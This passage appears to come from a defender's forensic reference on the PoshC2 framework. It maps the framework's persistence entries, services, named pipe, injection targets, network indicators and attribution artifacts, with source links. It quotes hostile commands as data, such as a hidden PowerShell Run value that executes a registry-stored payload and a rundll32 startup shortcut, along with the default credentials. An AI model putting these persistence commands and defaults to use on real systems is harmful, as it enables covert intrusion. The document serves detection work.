  scripts, `Get-Netstat`, `HostEnum`, `PowerUp`, `PowerUpSQL`) also write under `%TEMP%` or `C:\`;
  their exact names and whether they clean up were not traced line by line.

### Persistence

Each runs only when the operator issues the command; none is installed by default.

| Command | What it leaves | Source |
| --- | --- | --- |
| `install-persistence` (method 1, the default) | Registry value `HKCU\Software\Microsoft\Windows\currentversion\themes\Wallpaper777` holding the whole payload, and Run value `HKCU\Software\Microsoft\Windows\currentversion\run\IEUpdate` running `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -exec bypass -Noninteractive -windowstyle hidden -c iex (Get-ItemProperty ...).Wallpaper777` | [Stage2-Core.ps1:154-165](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/modules/Stage2-Core.ps1#L154-L165) |
| `install-persistence 2` | Value `...\themes\Wallpaper555` and scheduled task `IEUpdate` run every 240 minutes (`schtasks /sc minute /mo 240`) | [Stage2-Core.ps1:166-173](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/modules/Stage2-Core.ps1#L166-L173) |
| `install-persistence 3` | Value `...\themes\Wallpaper666` and shortcut `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\IEUpdate.lnk` starting `powershell.exe` minimized (window style 7) | [Stage2-Core.ps1:174-192](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/modules/Stage2-Core.ps1#L174-L192) |
| `installexe-persistence` | Shortcut `...\Startup\WinLogon.lnk` running `rundll32.exe shell32.dll,ShellExec_RunDLL %temp%\winlogon.exe` for an executable the operator uploaded to `%TEMP%\Winlogon.exe`; both files have their times set to `01/03/2008 12:12 pm` | [Stage2-Core.ps1:194-217](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/modules/Stage2-Core.ps1#L194-L217) |
| `install-servicelevel-persistence` | Service `CPUpdater`, display name `CheckpointServiceUpdater`, `start= auto`, binary path `cmd /c <batch payload text>`; `remove-servicelevel-persistence` deletes it | [PSHandler.py:335-344](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/client/command_handlers/PSHandler.py#L335-L344), [PSHandler.py:368](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/client/command_handlers/PSHandler.py#L368) |
| `Invoke-WMIEvent` | In namespace `root\subscription`, an `__EventFilter` and a `CommandLineEventConsumer` named by `-Name` and a `__FilterToConsumerBinding`; fires daily at 09:30 unless `-Hour` and `-Minute` are given | [Invoke-WMIEvent.ps1:17-36](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/modules/Invoke-WMIEvent.ps1#L17-L36) |
| Python implant `install-persistence` | Hidden folder `~/.<uuid hex>/` with `<uuid hex>_psh.sh` and a user crontab line `* 10 * * * sh <file>`, which cron runs every minute from 10:00 to 10:59; `remove-persistence` removes lines containing `_psh.sh` and leaves the files | [Implant-Core.py:66-82](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/Implant-Core.py#L66-L82) |

The Python implant's own messages describe that crontab line as "everyday at 10am" and "every hour
at 10 minutes past the hour"
([Implant-Core.py:77](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/Implant-Core.py#L77),
[PyHandler.py:340](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/client/command_handlers/PyHandler.py#L340));
the line itself is what cron runs. No macOS persistence (LaunchAgent, `launchctl`) was found in
the JXA or Python implant source. What the native Linux implant does is not determined.

Related changes that are not persistence: `EnableRDP` sets `fDenyTSConnections` to `0` under
`HKLM:\System\CurrentControlSet\Control\Terminal Server` and `UserAuthentication` to `1` under
its `WinStations\RDP-Tcp` key, and enables the Remote Desktop firewall rules (on PowerShell 2 it
adds a `netsh` rule named `Remote Desktop`)
([Stage2-Core.ps1:101-116](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/modules/Stage2-Core.ps1#L101-L116)).

### Services, named pipes and processes

- **Services.** Besides `CPUpdater` above, `get-system` creates service `CPUpdaterMisc` (display
  name `CheckpointServiceModule`), starts it and deletes it
  ([PSHandler.py:439-457](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/client/command_handlers/PSHandler.py#L439-L457)).
  `invoke-psexec` and `invoke-smbexec` create a service with a random 20-letter name drawn from
  `A` to `Y` unless `-Service` names one, run `%COMSPEC% /C <command>` and delete the service
  ([Invoke-PsExec.ps1:25-29](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/modules/Invoke-PsExec.ps1#L25-L29),
  [Invoke-PsExec.ps1:1162-1168](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/modules/Invoke-PsExec.ps1#L1162-L1168),
  [Invoke-SMBExec.ps1:1162-1166](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/modules/Invoke-SMBExec.ps1#L1162-L1166),
  [Invoke-SMBExec.ps1:1193](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/modules/Invoke-SMBExec.ps1#L1193)). `sharpsc`,
  `sharpwmi`, `dcomexec` and the other lateral-movement commands run names and commands the
  operator supplies; no fixed name was found for them.
- **Named pipe.** A named pipe is a channel between processes, reachable over the network
  through SMB. The PBind ("pipe bind") dropper listens on the pipe `jaccdpqnvbrrxlaf`
  (`\\.\pipe\jaccdpqnvbrrxlaf`), opened read-write to Everyone with one instance, and expects the
  secret `mtkn4`; a wrong secret gets the reply `Microsoft Error: 151337`
  ([config-template.yml:58-59](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/config-template.yml#L58-L59),
  [NamedPipeComms.cs:163-171](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/sharp-dropper/NamedPipeComms.cs#L163-L171),
  [NamedPipeComms.cs:106-112](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/sharp-dropper/NamedPipeComms.cs#L106-L112)).
  Both are the `PBindPipeName` and `PBindSecret` settings and can be typed at the
  `create-pbind-payloads` prompt. Another implant connects to it with
  `NamedPipeClientStream` from `Invoke-Pbind`
  ([Invoke-Pbind.ps1:463](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/modules/Invoke-Pbind.ps1#L463)).
- **Daisy chain.** `Invoke-DaisyChain` starts an HTTP listener inside an implant on a port the
  operator gives and adds an inbound firewall rule named with 15 random lowercase letters and
  digits, unless `-NoFWRule` is given
  ([Invoke-DaisyChain.ps1:43](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/modules/Invoke-DaisyChain.ps1#L43),
  [Invoke-DaisyChain.ps1:98-104](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/modules/Invoke-DaisyChain.ps1#L98-L104),
  [Invoke-DaisyChain.ps1:169-180](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/modules/Invoke-DaisyChain.ps1#L169-L180)).
- **Injection target (spawn-to).** The PowerShell `migrate` command starts a new process and
  injects the implant into it: by default `C:\Windows\system32\netsh.exe`, or
  `C:\Windows\Syswow64\netsh.exe` for `-x86` on a 64-bit host, created suspended unless
  `-NotSuspended` is given; `-procpath`, `-procid` and `-ParentID` (a spoofed parent) change it
  ([Inject-Shellcode.ps1:1](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/modules/Inject-Shellcode.ps1#L1),
  [Inject-Shellcode.ps1:62-88](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/modules/Inject-Shellcode.ps1#L62-L88)). The C#
  injection commands (`inject-shellcode`, `inject-dll`, `sharpcreateproc` and others) take the
  process from the command line; whether the compiled C# implant has a default is not determined.
- **Process shapes.** `payload.bat` and the one-liners start `powershell.exe` with
  `-exec bypass -Noninteractive -windowstyle hidden -e`. `dropper_ps_v2.exe` and
  `dropper_ps_v4.exe` host PowerShell inside their own process, so no `powershell.exe` child
  appears (inferred from the build and the runner template, not tested). `StartAnotherImplant`
  (`sai`) starts a hidden `cmd /c <payload>`, through `%windir%\sysnative\` when a 32-bit implant
  runs on a 64-bit host
  ([Stage2-Core.ps1:40-43](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/modules/Stage2-Core.ps1#L40-L43),
  [Stage2-Core.ps1:60-73](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/modules/Stage2-Core.ps1#L60-L73)). The JXA implant runs
  commands through `doShellScript`
  ([Implant-Core.js:97-103](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/Implant-Core.js#L97-L103)).
- **What the implant reports.** The C# dropper sends its own process name and ID, marks the user
  name with `*` when it runs with high integrity, and sets its working folder to `%windir%`
  ([Utils.cs:12-36](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/sharp-dropper/Utils.cs#L12-L36)).

### Network defaults

Every value from `config.yml` is copied into the stagers when they are built.

| Value | Default | Where it is set | Source |
| --- | --- | --- | --- |
| Listener | port `443` on `0.0.0.0`, TLS with `posh.crt` when the comms URLs use `https` (the default `https://127.0.0.1`) | `BindIP`, `BindPort`, `PayloadComms` | [config-template.yml:18-19](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/config-template.yml#L18-L19), [config-template.yml:26-27](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/config-template.yml#L26-L27), [C2Server.py:576-590](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/C2Server.py#L576-L590) |
| User-Agent | `Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/80.0.3987.122 Safari/537.36` | `UserAgent` (the value `default` is refused) | [config-template.yml:10](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/config-template.yml#L10), [Config.py:69-72](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Config.py#L69-L72) |
| `Referer` header | sent empty by the PowerShell, C# and JXA stagers | `Referer` | [config-template.yml:37](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/config-template.yml#L37), [dropper.ps1:69](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/dropper.ps1#L69), [HttpComms.cs:184](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/sharp-dropper/HttpComms.cs#L184), [dropper_jxa.js:183](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/dropper_jxa.js#L183) |
| Cookie | `Cookie: SessionID=<encrypted>`; the first request carries the encrypted `domain;user;host;arch;pid;process;url id` | fixed in source | [dropper.ps1:80](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/dropper.ps1#L80), [dropper.ps1:92](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/dropper.ps1#L92), [HttpComms.cs:187](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/sharp-dropper/HttpComms.cs#L187), [dropper_jxa.js:181](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/dropper_jxa.js#L181) |
| URL paths | the paths of `resources/urls.txt` (such as `/adsense/troubleshooter/1631343/` and `/Philips/v902/`), each cut to its path part with a trailing `/` | the file, or `UrlConfig: wordlist` for random paths from `resources/wordlist.txt` | [urls.txt:1-32](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/urls.txt#L1-L32), [UrlConfig.py:54-76](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/UrlConfig.py#L54-L76), [Config.py:100-105](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Config.py#L100-L105) |
| C# beacon request | `<server>/<url path><new GUID>/?<implant id>` | fixed shape | [HttpComms.cs:138-142](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/sharp-dropper/HttpComms.cs#L138-L142) |
| Stage request | the first path of the project's list, followed by a suffix naming the implant type: none (PowerShell), `?n` (native Windows), `?c` (C#), `?m` (Python), `?j` (JXA), `?e` (native Linux), `?p` (PowerShell through a proxy), `?d` (PowerShell daisy) and the combinations `?p?n`, `?p?c`, `?p?m`, `?p?e`, `?d?c`, `?d?m` | fixed suffixes | [Helpers.py:151-154](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/database/Helpers.py#L151-L154), [C2Server.py:122-149](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/C2Server.py#L122-L149) |
| Hosted payloads | under one random path of the list: `s/86/portal`, `s/64/portal`, `_bs`, `_rp`, `_cs`, `_py` | fixed suffixes | [C2Server.py:447-509](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/C2Server.py#L447-L509) |
| Python implant request | `<server>/<random url path><uri>` with `User-agent` and, when set, `Host` | `UserAgent` | [Implant-Core.py:100-106](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/Implant-Core.py#L100-L106) |
| Server replies | `Server: Apache` with an empty version; unknown GETs get a 404 page ending `<address>IIS ASP.NET 2.0.43451 Server</address>`; POSTs get one of six `200_response*.html` pages | `ServerHeader`; the files in `resources/responses/` | [config-template.yml:38](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/config-template.yml#L38), [C2Server.py:54-60](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/C2Server.py#L54-L60), [C2Server.py:244-251](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/C2Server.py#L244-L251), [404_response.html:8](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/responses/404_response.html#L8), [Core.py:28-29](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Core.py#L28-L29) |
| TLS certificate | self-signed, subject `C=US, ST=Minnesota, L=Minnetonka, O=Pajfds, OU=Jethpro, CN=P18055077`, serial `1000`, RSA 2048, SHA-1, valid 10 years | constants in `Config.py`; a `posh.crt` and `posh.key` already in the project folder are kept | [Config.py:159-168](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Config.py#L159-L168), [Cert.py:19-39](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Cert.py#L19-L39) |
| Timing | sleep `5s`, jitter `0.20`; the C# dropper falls back to `30s` and `0.2` on a bad value; stage retries on, first wait 60 seconds, doubling, 30 attempts | `DefaultSleep`, `Jitter`, `PayloadStageRetries*` | [config-template.yml:39-46](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/config-template.yml#L39-L46), [Config.cs:109](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/sharp-dropper/Config.cs#L109), [Config.cs:131](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/sharp-dropper/Config.cs#L131) |
| Kill date and domain check | kill date `2999-01-01`; no domain check (when set, the stager runs only where the user's domain name contains the value) | `KillDate`, `PayloadDomainCheck` | [config-template.yml:11](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/config-template.yml#L11), [config-template.yml:47](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/config-template.yml#L47), [Program.cs:76](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/payload-templates/sharp-dropper/Program.cs#L76) |

The quickstart one-liner that fetches `_rp` turns off certificate checking with
`ServerCertificateValidationCallback = {$true}`
([Payloads.py:171-180](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/payloads/Payloads.py#L171-L180)).

### What the operating system records

These actions leave records described in the operating-system map:

- `powershell.exe` command lines from the batch payload, the one-liners and the persistence
  entries: [Process creation](../offensive-frameworks.md#process-creation) and
  [Script execution](../offensive-frameworks.md#script-execution).
- Services `CPUpdater`, `CPUpdaterMisc` and the random 20-letter PsExec service:
  [Service install](../offensive-frameworks.md#service-install).
- Task `IEUpdate`: [Scheduled tasks](../offensive-frameworks.md#scheduled-tasks).
- Run value `IEUpdate`, the Startup shortcuts, the WMI subscription and the Python implant's
  crontab line: [Persistence locations](../offensive-frameworks.md#persistence-locations).
- The PBind pipe: [Named pipes](../offensive-frameworks.md#named-pipes).
- `Public.ost`, the share-lure files and the `/tmp` files:
  [File creation](../offensive-frameworks.md#file-creation) and
  [Temp directories](../offensive-frameworks.md#temp-directories).
- Droppers run from disk: [Execution records](../offensive-frameworks.md#execution-records).
- The beacon's User-Agent, cookie and paths, where a proxy or web server logs them:
  [Web server access logs](../offensive-frameworks.md#web-server-access-logs).
- The Python implant's commands run through `sh`: [Shells](../offensive-frameworks.md#shells).

### When the server runs on a compromised host

If the server or console runs on a host under investigation, look for `/var/poshc2/` (on macOS
also `/private/var/poshc2/`) with `CURRENT_PROJECT` and the project folders listed in
[Server and client state](#server-and-client-state), the install folder (`/opt/PoshC2` by
default) and the `posh*` links in `/usr/local/bin/`, the units
`/lib/systemd/system/poshc2.service` and `poshc2.api.service`, and `/tmp/pythoncore.py`. The
project's `webserver.log` lists every implant check-in with its source address, and its
`downloads/` folder holds what was taken from targets. A Docker run leaves the same host folder,
mounted into a container labeled `posh-server` or `posh-client`
([posh-docker-server:36](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/scripts/posh-docker-server#L36),
[posh-docker:36](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/scripts/posh-docker#L36)).

## Attribution

Framework attribution. The values below are fixed in PoshC2's source or shipped defaults; how
often operators change each is an inference, since the source shows only that a value is a
setting.

| Artifact | Side | How distinctive | How often changed |
| --- | --- | --- | --- |
| `Cookie: SessionID=` with a path from `urls.txt` plus a GUID and `/?<number>` | network | High as a combination; the cookie name alone is common | Cookie and path shape are not settings (inference: rarely changed) |
| The paths in `resources/urls.txt` | network | High for exact matches | Editable file (inference: changed by careful operators) |
| `Server: Apache` with a 404 page naming `IIS ASP.NET 2.0.43451 Server` | network | High: the two server names contradict each other | `ServerHeader` is a setting; the page is a file |
| TLS subject `CN=P18055077, O=Pajfds, OU=Jethpro` | network | High | Constants in code; an operator can supply a certificate (inference: often replaced behind a redirector) |
| Pipe `jaccdpqnvbrrxlaf`, secret `mtkn4`, reply `Microsoft Error: 151337` | victim | High | Settings; the reply text is fixed |
| `C:\Users\Public\Public.ost` | victim | Medium to high | `FCommFilePath` |
| `IEUpdate`, `Wallpaper777`, `Wallpaper555`, `Wallpaper666`, `WinLogon.lnk`, services `CPUpdater` and `CPUpdaterMisc` with display names `CheckpointServiceUpdater` and `CheckpointServiceModule` | victim | High, above all together | Fixed in module source |
| C# dropper metadata: title `System.Config.Manager.exe`, product `Config Manager`, GUID `D04EC694-31D4-4075-9E29-1650D6477AD3` | victim files | High; does not depend on the file's hash | Source change only |
| Suspended `netsh.exe` as an injection target | victim | Low alone, medium with the rows above | `-procpath` |
| `powershell -exec bypass -Noninteractive -windowstyle hidden -e` | victim | Low alone (a common form) | Template text |
| `/var/poshc2/<project>/` with `PoshC2.SQLite`, `webserver.log` and `.*-history` files | operator | High | Fixed path |

AI-driven operation. PoshC2 has no AI or MCP surface, and nothing in its records tells an
operator who is a person from an AI agent driving the console or the web API. The only operator
field is the name in `tasks.user`, which is whatever the console was started with; an agent
using the console or the API (default login `poshc2` / `change_on_install`) would write ordinary
task rows. A victim host would show the same artifacts either way.

## Confidence

- High: the operator-side paths, files, table columns and time formats, read from the code that
  writes them.
- High: the default names, settings and network values of the text templates and PowerShell
  modules; each is a template value or a module default in the source.
- Not determined: what the compiled C# implant core, the native Windows implant, the native Linux
  dropper and `stage2core.so` do on a target (process names, files, persistence, injection
  defaults); only binaries are in `resources/payload-templates/`.
- Not determined: the exact temp-file names and cleanup of the third-party PowerShell modules
  under `resources/modules/` (UAC bypasses, `HostEnum`, `PowerUp`, `PowerUpSQL`, `Get-Netstat`).
- Not determined: whether `/var/poshc2/` and `/private/var/poshc2/` are the same folder on a
  given macOS host; the Python code opens the first and the shell scripts the second
  ([Config.py:11](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/poshc2/server/Config.py#L11),
  [_posh-common:14](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/resources/scripts/_posh-common#L14)).
- Not determined: the address and port the web API listens on; `start_api.py` calls Flask's
  `app.run(debug=True)` with no address ([start_api.py:551-553](https://github.com/nettitude/PoshC2/blob/44ed6c056bab73c9326e536fa64322c1bbb812fc/start_api.py#L551-L553)).
- Not determined: what an earlier release wrote differently; the shallow clone held no tags.
- Not determined: where `pipenv` puts the virtual environment; that is `pipenv`'s own choice.
